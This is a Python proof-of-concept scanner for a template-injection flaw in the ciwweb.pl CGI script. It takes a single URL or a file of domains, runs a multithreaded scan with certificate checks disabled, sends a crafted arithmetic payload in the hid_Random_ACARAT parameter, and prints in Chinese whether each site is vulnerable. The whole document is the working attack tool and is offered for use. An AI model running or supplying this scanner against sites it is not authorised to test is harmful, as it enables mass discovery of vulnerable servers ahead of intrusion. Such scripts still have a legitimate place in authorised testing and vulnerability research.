import textwrap
import requests
import argparse
from multiprocessing.dummy import Pool
import urllib3

urllib3.disable_warnings()


def update(url):
    if 'http' not in url:
        return f'http://{url}'
    else:
        return url


def main(file):
    urls = []
    with open(file, 'r+') as f:
        for i in f.readlines():
            domain = i.strip()
            urls.append(update(domain))
    try:
        pool = Pool(30)
        pool.map(check, urls)
    except Exception as e:
        pass


def check(url):
    domain = update(url)
    domain_l = f'{domain}/cgi-bin/ciwweb.pl?hid_javascript=1&hid_Random_ACARAT=[%25123*321%25]&hid_Random_ACARAT=x'

    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.6533.100 Safari/537.36',
        'Connection': 'keep-alive',
        'Accept': '*/*'
    }

    response = requests.get(domain_l,headers=headers, verify=False, timeout=5)
    if response.status_code == 200 and 'value' in response.text:
        print(f"[*]{domain}存在模板注入漏洞")
    else:
        print(f"[-]{domain}不存在模板注入漏洞")


if __name__ == '__main__':
    banner = '''
    _______________.___.    ____.
    \______   \__  |   |   |    |
     |       _//   |   |   |    |
     |    |   \\____   /\__|    |
     |____|_  // ______\________|
            \/ \/                
        '''
    print(banner)
    parser = argparse.ArgumentParser(formatter_class=argparse.RawDescriptionHelpFormatter,
                                     epilog=textwrap.dedent('使用说明: 将漏洞验证内容编写至POCS.py文件'))
    parser.add_argument("-u", dest="url", type=str, help="URL")
    parser.add_argument("-f", dest="file", type=str, help="FILE")
    args = parser.parse_args()
    if args.url:
        check(args.url)
    elif args.file:
        main(args.file)